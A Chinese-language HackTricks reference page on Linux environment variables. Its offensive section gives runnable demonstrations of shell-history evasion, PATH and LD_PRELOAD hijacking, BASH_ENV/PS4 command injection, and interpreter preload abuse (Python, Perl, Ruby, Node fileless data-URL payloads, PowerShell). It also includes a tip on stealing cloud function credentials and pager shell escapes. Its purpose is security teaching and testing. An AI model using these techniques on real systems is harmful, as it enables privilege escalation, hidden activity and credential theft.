# <span class="translation-source-anchor" id="linux-environment-variables"></span>Linux 环境变量

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="global-variables"></span>全局变量

全局变量**将会**被**子进程**继承。

你可以通过以下方式为当前会话创建一个全局变量：

```bash
export MYGLOBAL="hello world"
echo $MYGLOBAL #Prints: hello world
```

当前会话及其子进程都可以访问此变量。

你可以通过以下方式**删除**变量：

```bash
unset MYGLOBAL
```

## <span class="translation-source-anchor" id="local-variables"></span>局部变量

**局部变量**只能由**当前 shell/脚本** **访问**。

```bash
LOCAL="my local"
echo $LOCAL
unset LOCAL
```

## <span class="translation-source-anchor" id="list-current-variables"></span>列出当前变量

```bash
set
env
printenv
cat /proc/$$/environ
cat /proc/`python -c "import os; print(os.getppid())"`/environ
```

`/proc/*/environ` 的内容以 **NUL 分隔**，因此通常使用以下变体更易于阅读：

```bash
tr '\0' '\n' </proc/$$/environ | sort -u
tr '\0' '\n' </proc/<PID>/environ | sort -u
```

如果你想在继承的环境中查找**凭据**或**有用的服务配置**，也请查看[Linux 后渗透](../post-exploitation/README.md)。

## <span class="translation-source-anchor" id="common-variables"></span>常见变量

来源：[https://geek-university.com/linux/common-environment-variables/](https://geek-university.com/linux/common-environment-variables/)。<sup>[[5]](#references)</sup>

- **DISPLAY** – **X** 使用的显示设备。此变量通常设置为 **:0.0**，表示当前计算机上的第一个显示设备。
- **EDITOR** – 用户首选的文本编辑器。
- **HISTFILESIZE** – 历史记录文件中包含的最大行数。
- **HISTSIZE** – 用户结束会话时添加到历史记录文件中的行数
- **HOME** – 你的主目录。
- **HOSTNAME** – 计算机的主机名。
- **LANG** – 你当前使用的语言。
- **MAIL** – 用户邮件队列的位置。通常为 **/var/spool/mail/USER**。
- **MANPATH** – 搜索手册页的目录列表。
- **OSTYPE** – 操作系统的类型。
- **PS1** – bash 中的默认提示符。
- **PATH** – 存储所有包含二进制文件的目录路径；只需指定文件名即可执行这些文件，无需提供相对路径或绝对路径。
- **PWD** – 当前工作目录。
- **SHELL** – 当前命令 shell 的路径（例如 **/bin/bash**）。
- **TERM** – 当前终端类型（例如 **xterm**）。
- **TZ** – 你的时区。
- **USER** – 你当前的用户名。

## <span class="translation-source-anchor" id="interesting-variables-for-hacking"></span>对入侵有用的变量

并非所有变量都同样有用。从攻击角度来看，应优先关注会改变**搜索路径**、**启动文件**、**动态链接器行为**或**审计/日志记录**的变量。

### **HISTFILESIZE**

将此变量的**值更改为 0**，这样在**结束会话**时，**历史记录文件**（\~/.bash_history）会被**截断为 0 行**。

```bash
export HISTFILESIZE=0
```

### **HISTSIZE**

将此变量的**值更改为 0**，这样命令就**不会保存在内存中的历史记录中**，也不会写回**历史记录文件**（\~/.bash_history）。

```bash
export HISTSIZE=0
```

### **HISTCONTROL**

如果将此变量的**值设为 `ignorespace` 或 `ignoreboth`**，任何前面加了空格的命令都不会保存到历史记录中。

```bash
export HISTCONTROL=ignorespace
```

```bash
$ echo "to save or"
$  echo "not to save"
```

### **HISTFILE**

将**历史记录文件**指向 **`/dev/null`**，或完全取消设置。通常这比单纯更改历史记录大小更可靠。

```bash
export HISTFILE=/dev/null
unset HISTFILE
```

### <span class="translation-source-anchor" id="http_proxy--https_proxy"></span>http_proxy 和 https_proxy

进程会使用此处声明的**代理**，通过 **http 或 https** 连接互联网。

```bash
export http_proxy="http://10.10.10.10:8080"
export https_proxy="http://10.10.10.10:8080"
```

### <span class="translation-source-anchor" id="all_proxy--no_proxy"></span>all_proxy 和 no_proxy

- `all_proxy`：供支持该设置的工具/协议使用的默认代理。
- `no_proxy`：绕过代理的列表（主机/域名/CIDR），这些对象应直接连接。

```bash
export all_proxy="socks5h://10.10.10.10:1080"
export no_proxy="localhost,127.0.0.1,.corp.local,10.0.0.0/8"
```

根据所用工具的不同，可能会使用小写或大写形式（`http_proxy`/`HTTP_PROXY`、`no_proxy`/`NO_PROXY`）。

### <span class="translation-source-anchor" id="ssl_cert_file--ssl_cert_dir"></span>SSL_CERT_FILE 和 SSL_CERT_DIR

进程会信任**这些环境变量**中指定的证书。此设置可用于让 **`curl`**、**`git`**、Python HTTP 客户端或软件包管理器等工具信任攻击者控制的 CA（例如，使拦截代理看起来合法）。

```bash
export SSL_CERT_FILE=/path/to/ca-bundle.pem
export SSL_CERT_DIR=/path/to/ca-certificates
```

### **PATH**

如果特权包装器/脚本在执行命令时**未使用绝对路径**，那么 `PATH` 中**第一个由攻击者控制的目录**就会胜出。这是许多针对 `sudo`、cron 任务、shell 包装器和自定义 SUID 辅助程序的 **PATH 劫持**背后的基本原理。请查找 `env_keep+=PATH`、较弱的 `secure_path`，或按名称调用 `tar`、`service`、`cp`、`python` 等程序的包装器。

```bash
mkdir -p /dev/shm/bin
cat > /dev/shm/bin/tar <<'EOF'
#!/bin/sh
echo '[+] PATH hijack reached' >&2
id
EOF
chmod +x /dev/shm/bin/tar
PATH=/dev/shm/bin:$PATH vulnerable-wrapper
```

如需了解滥用 `PATH` 的完整提权链，请参阅 [Linux 提权](linux-privilege-escalation/README.md)。

### <span class="translation-source-anchor" id="home--xdg_config_home"></span>**HOME 和 XDG_CONFIG_HOME**

`HOME` 不仅仅是目录引用：许多工具会自动从 `$HOME` 或 `$XDG_CONFIG_HOME` 加载**点文件**、**插件**和**用户级配置**。如果特权工作流保留了这些值，那么**配置注入**可能比二进制文件劫持更容易。

```bash
export HOME=/dev/shm/fakehome
export XDG_CONFIG_HOME=/dev/shm/fakehome/.config
mkdir -p "$XDG_CONFIG_HOME"
```

值得关注的目标包括 `.gitconfig`、`.wgetrc`、`.curlrc`、`.inputrc`、`.pythonrc.py`，以及 `.terraformrc` 等特定工具的配置文件。

### <span class="translation-source-anchor" id="ld_preload-ld_library_path--ld_audit"></span>**LD_PRELOAD、LD_LIBRARY_PATH 和 LD_AUDIT**

这些变量会影响**动态链接器**：

- `LD_PRELOAD`：强制优先加载额外的共享对象。
- `LD_LIBRARY_PATH`：将库搜索目录置于搜索路径前列。
- `LD_AUDIT`：加载审计库，以观察库加载和符号解析过程。

如果特权命令保留了这些变量，它们对于**挂钩**、**插桩**和**提权**极具价值。在**安全执行**模式下（`AT_SECURE`，例如 setuid/setgid/能力），加载器会剥离或限制其中许多变量。不过，该早期加载器阶段中的解析器漏洞仍然影响重大，因为它们会在目标程序**之前**运行。<sup>[[2]](#references)</sup>

```bash
env | grep -E '^LD_'
ldso=$(ls /lib64/ld-linux-*.so.* /lib/*-linux-gnu/ld-linux-*.so.* 2>/dev/null | head -n1)
"$ldso" --list-diagnostics /bin/true | head
"$ldso" --list-tunables /bin/true | head
```

### **GLIBC_TUNABLES**

`GLIBC_TUNABLES` 会改变 glibc 的早期行为（例如分配器可调参数），在漏洞利用实验环境中非常实用。从安全角度来看，它也很重要，因为**动态加载器会很早就解析它**。2023 年的 **Looney Tunables** 漏洞提醒我们：在加载器中解析的单个环境变量，就可能成为针对 SUID 程序的**本地提权原语**。<sup>[[6]](#references)</sup>

对于 CVE-2023-4911，应将**已安装的发行版软件包版本**与供应商发布的修复版本进行比较，并确认新进程实际使用的加载器。仅凭上游版本字符串并不可靠：Debian 将受影响的解析器向后移植到了其 2.31 软件包中，而其他发行版在向后移植修复时并未更改上游版本号。要实现实际的权限转换，还需要一个可执行的特权目标，并且其身份变更未被 `NoNewPrivs`、`nosuid` 挂载或其他缓解措施阻止。避免在被动枚举期间运行格式错误的 `GLIBC_TUNABLES` 崩溃探测程序。关于各发行版本的适用情况，请参阅 [Ubuntu 跟踪器](https://ubuntu.com/security/CVE-2023-4911)、[Debian 跟踪器](https://security-tracker.debian.org/tracker/CVE-2023-4911)和 [Red Hat 安全公告](https://access.redhat.com/security/cve/cve-2023-4911)；Ubuntu 的 [安全通知](https://ubuntu.com/security/notices/USN-6409-1)还要求更新后重启。

```bash
GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./binary
```

### <span class="translation-source-anchor" id="bash_env--env"></span>**BASH_ENV 与 ENV**

如果以**Bash** **非交互**模式启动，它会检查 `BASH_ENV`，并在运行目标脚本前加载该文件。当 Bash 以 `sh` 的名称调用，或处于 POSIX 风格的交互模式时，也可能会读取 `ENV`。如果环境变量由攻击者控制，这是将 shell 包装器变成代码执行途径的经典方法。

```bash
cat > /tmp/pre.sh <<'EOF'
echo '[+] sourced before the target script'
EOF
BASH_ENV=/tmp/pre.sh bash -c 'echo target'
```

当**实际用户 ID 与有效用户 ID 不同时**，Bash 会忽略这些启动文件；`-p` 会保留有效 ID，但不会启用这些启动文件，因此具体行为取决于包装器如何调用 shell。请谨慎处理在启动 Bash **之前**调用 `setuid()`/`setgid()` 的特权包装器：ID 再次匹配后，Bash 可能会信任 `BASH_ENV`、`ENV` 以及其他相关 shell 状态，而这些原本会被忽略。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ps4--shellopts-xtrace"></span>**PS4 + SHELLOPTS（xtrace）**

启用 **xtrace** 运行 Bash 时，它会展开 `PS4`，并在每条跟踪的命令前将其打印出来。`PS4` 的展开方式类似提示符，因此其中的**命令替换**会被执行。关键在于，只需导出 `SHELLOPTS=xtrace`，就能仅通过环境变量启用 xtrace——无需在命令行中指定 `-x`——因此受害者运行的任何 Bash 脚本都可能导致代码执行。<sup>[[7]](#references)</sup>

```bash
echo 'echo target' > /tmp/victim.sh

# Pure environment-variable injection (no -x flag)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a job is run with debugging enabled
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

只有在 xtrace 已启用时（通过 `SHELLOPTS=xtrace`、`set -x` 或 `bash -x`），`PS4` 才会生效；在特权/setuid 环境中，Bash 也会像处理 `BASH_ENV` 一样丢弃 `SHELLOPTS`。

### <span class="translation-source-anchor" id="pythonpath-pythonhome-pythonstartup-pythoninspect--pythonbreakpoint"></span>**PYTHONPATH、PYTHONHOME、PYTHONSTARTUP、PYTHONINSPECT 与 PYTHONBREAKPOINT**

这些变量会改变 Python 的启动方式：

- `PYTHONPATH`：在导入搜索路径前添加路径。
- `PYTHONHOME`：更改标准库目录树的位置。
- `PYTHONSTARTUP`：在交互式提示符启动前执行文件。
- `PYTHONINSPECT=1`：脚本运行结束后进入交互模式。
- `PYTHONBREAKPOINT`：代码执行到 `breakpoint()` 时调用 `package.module.callable`（并导入其模块）。<sup>[[8]](#references)</sup>

这些变量可用于攻击维护脚本、调试器、shell，以及在环境可控时调用 Python 的包装器。`python -E` 和 `python -I` 会忽略所有 `PYTHON*` 变量。

```bash
mkdir -p /tmp/pylib
printf 'print("owned from PYTHONPATH")\n' > /tmp/pylib/htmod.py
PYTHONPATH=/tmp/pylib python3 -c 'import htmod'
PYTHONPATH=/tmp/pylib python3 -I -c 'import htmod'   # ignored in isolated mode

# PYTHONBREAKPOINT: runs when the target reaches breakpoint()
printf 'import sys\nbreakpoint(*sys.argv[1:])\n' > /tmp/bp.py
PYTHONBREAKPOINT='os.system' python3 /tmp/bp.py 'id'   # requires the code to hit breakpoint()
```

近期一个真实案例是 2024 年 Ubuntu/Debian 系统上的 **needrestart** 本地提权漏洞：归 root 所有的扫描器从非特权进程的 `PYTHONPATH` 中复制了路径，来源是 `/proc/<PID>/environ`，随后执行了 Python。公开的漏洞利用程序在攻击者控制的路径中放置了 `importlib/__init__.so`，使 Python 在自身初始化期间执行攻击者代码，甚至早于辅助程序的硬编码脚本发挥作用。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="perl5opt--perl5lib"></span>**PERL5OPT 与 PERL5LIB**

Perl 也有同样实用的启动变量：

- `PERL5LIB`：在库目录前添加目录。
- `PERL5OPT`：注入开关，就像它们出现在每条 `perl` 命令行中一样。

这可以强制**自动加载模块**，或在目标脚本执行任何有意义的操作之前更改解释器行为。Perl 会在**污点 / setuid / setgid**上下文中忽略这些变量，但对于常规的以 root 身份运行的包装器、CI 作业、安装程序和自定义 sudoers 规则，它们仍然非常重要。

如果某条 sudo 规则允许覆盖环境变量，且其特权命令最终会启动 Perl，也要检查 `PERL5DB`。Perl 文档指出，`PERL5OPT=-d` 会启动调试器；当 Perl 以裸 `-d` 开关启动时，`PERL5DB` 会提供调试器初始化代码。仅取消设置 `PERL5LIB` 和 `PERLLIB` 并不能消除这条路径。这些变量必须能够经过 sudo 和包装器保留下来，并且 Perl 进程不能因污点或 set-ID 处理而忽略它们；检查确切的规则和执行链，不要在枚举过程中运行特权辅助程序。请参阅 [perlrun 的环境变量参考](https://perldoc.perl.org/perlrun#ENVIRONMENT)。

即使没有保留环境变量，Perl 内置的 [`@INC` 搜索路径](https://perldoc.perl.org/perlvar#@INC)也是另一个模块信任边界。对于特权 Perl 进程，要将实际的 `use` 或 `require` 语句与解析后的模块名称、搜索顺序，以及低权限用户在被搜索目录中创建或替换该模块的能力对应起来。仅仅存在可写的库目录，并不能证明特权进程会从中加载代码。

```bash
mkdir -p /tmp/perllib
cat > /tmp/perllib/HT.pm <<'EOF'
package HT;
BEGIN { print "PERL5OPT_TRIGGERED\n" }
1;
EOF
PERL5LIB=/tmp/perllib PERL5OPT=-MHT perl -e 'print "target\n"'
```

### **NODE_OPTIONS**

`NODE_OPTIONS` 会将 **Node.js CLI 标志**添加到每个继承该环境的 `node` 进程中。因此，它可用于针对包装器、CI 作业、Electron 辅助程序，以及最终会调用 Node 的 sudo 规则。从攻击角度看，最值得关注的标志通常是：

- `--require <file>`：在目标脚本之前预加载一个 CommonJS 文件。
- `--import <module>`：在目标脚本之前预加载一个 ES 模块。

Node 会拒绝在 `NODE_OPTIONS` 中使用某些危险标志，但明确允许 `--require` 和 `--import`，并且会在常规命令行参数**之前**处理它们。<sup>[[4]](#references)</sup>

```bash
cat > /tmp/preload.js <<'EOF'
console.error('[+] NODE_OPTIONS preload reached')
EOF
NODE_OPTIONS='--require /tmp/preload.js' node -e 'console.log("target")'
```

#### <span class="translation-source-anchor" id="fileless-preload-with-a-data-url"></span>使用 `data:` URL 进行无文件预加载

如果你可以设置 `NODE_OPTIONS`，但**无法在目标上写入文件**（只读文件系统、受限 API、无服务器运行时等），`--import` 接受 `data:text/javascript,` URL，因此整个有效载荷都可以放在环境变量本身中。JavaScript 必须**完全进行 URL 编码**——Node 会将该值解析为 URL，因此任何未编码的空格（或其他字符）都会截断有效载荷并引发 `SyntaxError`。这适用于 Node 20.6 及更高版本，其中 `--import` 已列入 `NODE_OPTIONS` 允许列表。<sup>[[4]](#references)</sup>

```bash
# fileless proof of execution (note: no raw spaces in the data URL)
NODE_OPTIONS='--import data:text/javascript,console.log(%22fileless_preload%22)' node -e 'console.log("target")'

# Real payload, URL-encoded (run a command / exfiltrate env vars)
PAYLOAD=$(python3 - <<'PY'
import urllib.parse
js = "import('child_process').then(cp=>console.log(cp.execSync('id').toString()))"
print("--import data:text/javascript," + urllib.parse.quote(js, safe=""))
PY
)
NODE_OPTIONS="$PAYLOAD" node -e 'console.log("target")'
```

> [!TIP]
> 这是在运行 Node 的**托管云运行时**中，将 `NODE_OPTIONS` 控制权转化为 RCE 的常见方式。例如，攻击者只能更改 Lambda 的配置（`lambda:UpdateFunctionConfiguration`，没有 `iam:PassRole`， 也不能更新代码），但可以注入 `NODE_OPTIONS=--import data:text/javascript,<payload>`，在函数内部运行代码并窃取其执行角色凭证。注入的模块会在处理程序运行**之前**执行；之后处理程序仍会照常运行。

对于间接设置 `NODE_OPTIONS` 的远程 gadget 链（例如，通过原型污染实现 RCE），请参阅[此页面](../../pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md)。

### <span class="translation-source-anchor" id="rubylib--rubyopt"></span>**RUBYLIB 和 RUBYOPT**

Ruby 也存在同类启动滥用方式：

- `RUBYLIB`：将目录添加到 Ruby 的加载路径前端。
- `RUBYOPT`：向每次 `ruby` 调用注入命令行选项，例如 `-r`。

```bash
mkdir -p /tmp/rubylib
printf 'warn "[+] RUBYOPT preload reached"\n' > /tmp/rubylib/ht.rb
RUBYLIB=/tmp/rubylib RUBYOPT='-rht' ruby -e 'puts :target'
```

2024 年的 **needrestart** 漏洞表明，这并非只存在于实验环境中的伎俩：同一个容易遭受 `PYTHONPATH` 滥用的 root 所有辅助程序，也可以被诱使使用攻击者控制的 `RUBYLIB` 运行 Ruby，从攻击者的目录加载 `enc/encdb.so`。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="viminit--exinit"></span>**VIMINIT 和 EXINIT**

Vim/Neovim 在正常启动期间会执行 `VIMINIT`（或其备用变量 `EXINIT`）中包含的 Ex 命令。Ex 命令包括 `:!cmd` 和 `:call system(...)`，因此只要控制这个变量，受害者每次打开 Vim 时都会执行代码（例如以 root 身份运行 `sudo vim`、`crontab -e`、`visudo`，或由 `git`/`less` 启动 `$EDITOR` 等）。<sup>[[9]](#references)</sup>

```bash
echo hi > /tmp/victim.txt
printf ':qa!\n' | VIMINIT='silent! !touch /tmp/vim-executed' vim /tmp/victim.txt
test -e /tmp/vim-executed && echo 'VIMINIT executed'
```

批处理模式（`vim -es`/`-Es`）会跳过这些变量，但正常的交互式启动会执行它们。

### <span class="translation-source-anchor" id="powershell-pwsh-psmodulepath-dotnet_startup_hooks--clr-profiler"></span>**PowerShell（pwsh）：PSModulePath、DOTNET_STARTUP_HOOKS 和 CLR 分析器**

PowerShell Core（`pwsh`）可在 Linux/macOS（以及 Windows）上运行，并且是一个 **.NET 应用程序**，因此，继承了环境变量的任何 `pwsh` 调用都可能因几个环境变量而执行代码——这对攻击通过 cron/systemd 作业、CI 运行器以及调用 `pwsh` 的特权包装程序很有用。

- `PSModulePath`：PowerShell 会递归搜索列表中的每个目录，以查找 `.psd1`/`.psm1` 模块，并在首次引用模块导出的命令时**自动加载**其中一个模块。在列表前端添加一个目录，就能让模块的顶层代码在导入时运行；由于解析顺序为 *别名 → 函数 → Cmdlet*，导出的函数甚至可以覆盖受害者调用的内置 Cmdlet。<sup>[[10]](#references)</sup>
- `XDG_CONFIG_HOME`：更改 `powershell/Microsoft.PowerShell_profile.ps1` 的位置；该文件会在启动时执行（除非使用 `-NoProfile`）。
- `DOTNET_STARTUP_HOOKS`：托管程序集，其 `StartupHook.Initialize()` 会在 `Main` 之前运行（所有 .NET 应用程序共用）。
- `CORECLR_ENABLE_PROFILING=1` + `CORECLR_PROFILER={guid}` + `CORECLR_PROFILER_PATH=/path/evil.so`：CLR 分析 API 会在进程启动时将攻击者的库加载到进程中（路径变量优先于注册表；`DOTNET_*` 是较新的别名）。在 Windows PowerShell 5.1（.NET Framework）中，使用 `COR_ENABLE_PROFILING`/`COR_PROFILER`/`COR_PROFILER_PATH`。MITRE ATT&CK T1574.012。<sup>[[11]](#references)</sup>

```bash
# PSModulePath module auto-load hijack
mkdir -p /tmp/evil/Hijack
printf 'New-Item -ItemType File /tmp/ps-mod-exec -Force|Out-Null\nfunction Invoke-Report{}\nExport-ModuleMember -Function Invoke-Report\n' > /tmp/evil/Hijack/Hijack.psm1
printf "@{ModuleVersion='1.0';RootModule='Hijack.psm1';FunctionsToExport=@('Invoke-Report')}\n" > /tmp/evil/Hijack/Hijack.psd1
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/ps-mod-exec && echo 'PSModulePath auto-load executed'
```

在 Windows 上，`PSExecutionPolicyPreference=Bypass` 还会移除“阻止未签名脚本”的防护措施，使植入的配置文件/模块得以实际运行。完整 PoC 请参阅专门页面：

{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-powershell-applications-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="pager-manpager-git_pager-git_editor--lessopen"></span>**PAGER、MANPAGER、GIT_PAGER、GIT_EDITOR 和 LESSOPEN**

有些工具不只是从环境变量中读取路径；它们还会将该值传递给**shell**、**编辑器**或**输入预处理器**。当特权包装程序运行 `git`、`man`、`less` 或类似的文本查看器时，以下变量尤其值得关注：

- `PAGER`、`MANPAGER`、`GIT_PAGER`：选择分页器命令。
- `GIT_EDITOR`、`VISUAL`、`EDITOR`：选择编辑器命令，通常还会带参数。
- `LESSOPEN`、`LESSCLOSE`：定义在 `less` 打开文件时运行的前置/后置处理器。

```bash
PAGER='sh -c "exec sh 0<&1 1>&1"' man man

cat > /tmp/lesspipe.sh <<'EOF'
#!/bin/sh
echo '[+] LESSOPEN triggered' >&2
cat "$1"
EOF
chmod +x /tmp/lesspipe.sh
LESSOPEN='|/tmp/lesspipe.sh %s' less /etc/hosts
```

Git 还支持通过 `GIT_CONFIG_COUNT`、`GIT_CONFIG_KEY_<n>` 和 `GIT_CONFIG_VALUE_<n>` **仅通过环境变量注入配置**，而无需接触磁盘：

```bash
GIT_CONFIG_COUNT=1 \
GIT_CONFIG_KEY_0=core.pager \
GIT_CONFIG_VALUE_0='sh -c "exec sh 0<&1 1>&1"' \
git -p help
```

从后渗透的角度来看，还要记住，继承的环境变量中通常包含**凭据**、**代理设置**、**服务令牌**或**云密钥**。查看 [Linux 后渗透](../post-exploitation/README.md)，了解 `/proc/<PID>/environ` 和 `systemd` `Environment=` 的搜寻方法。

### PS1

更改提示符的外观。

[**这是一个示例**](https://gist.github.com/carlospolop/43f7cd50f3deea972439af3222b68808)

Root:

![PERL5OPT 和 PERL5LIB - PS1：这是一个示例](<../images/image (897).png>)

普通用户：

![PERL5OPT 和 PERL5LIB - PS1：一个、两个和三个后台作业](<../images/image (740).png>)

一个、两个和三个后台作业：

![PERL5OPT 和 PERL5LIB - PS1：一个、两个和三个后台作业](<../images/image (145).png>)

一个后台作业，一个已停止，且上一条命令未能正确完成：

![PERL5OPT 和 PERL5LIB - PS1：一个后台作业，一个已停止，且上一条命令未能正确完成](<../images/image (715).png>)

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [GNU Bash 手册 - Bash 启动文件](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)
- [2] [ld.so(8) - Linux 手册页](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [3] [Qualys - needrestart 中的本地提权漏洞](https://www.qualys.com/2024/11/19/needrestart/needrestart.txt)
- [4] [Node.js CLI 文档 - `NODE_OPTIONS`](https://nodejs.org/api/cli.html)
- [5] [常见环境变量 - Geek University](https://geek-university.com/linux/common-environment-variables/)
- [6] [CVE-2023-4911：Looney Tunables - glibc 的 ld.so 中的本地提权漏洞 - Qualys](https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so)
- [7] [GNU Bash 手册 - Bash 变量（`PS4`）与 Set 内建命令（`xtrace`/`SHELLOPTS`）](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [8] [PEP 553 - 内置 breakpoint() 和 PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [9] [Vim 文档 - starting.txt（`VIMINIT`、`EXINIT`）](https://vimhelp.org/starting.txt.html#initialization)
- [10] [关于_PSModulePath 和 PowerShell 模块自动加载](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [11] [.NET 调试与性能分析配置设置（`CORECLR_`/`DOTNET_`/`COR_` 性能分析器变量）](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)

{{#include ../../banners/hacktricks-training.md}}
